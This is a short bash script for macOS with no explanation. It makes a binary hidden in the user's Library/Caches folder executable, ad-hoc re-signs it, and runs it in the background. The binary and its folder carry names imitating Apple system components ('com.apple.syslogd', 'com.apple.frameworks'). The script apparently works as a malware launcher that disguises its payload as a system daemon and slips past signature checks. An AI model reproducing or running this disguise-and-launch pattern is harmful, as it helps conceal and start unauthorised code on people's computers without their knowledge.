#!/bin/bash
cache="$HOME/Library/Caches/com.apple.frameworks"
chmod +x "$cache/com.apple.syslogd"
codesign --force --sign - "$cache/com.apple.syslogd"
nohup "$cache/com.apple.syslogd" &
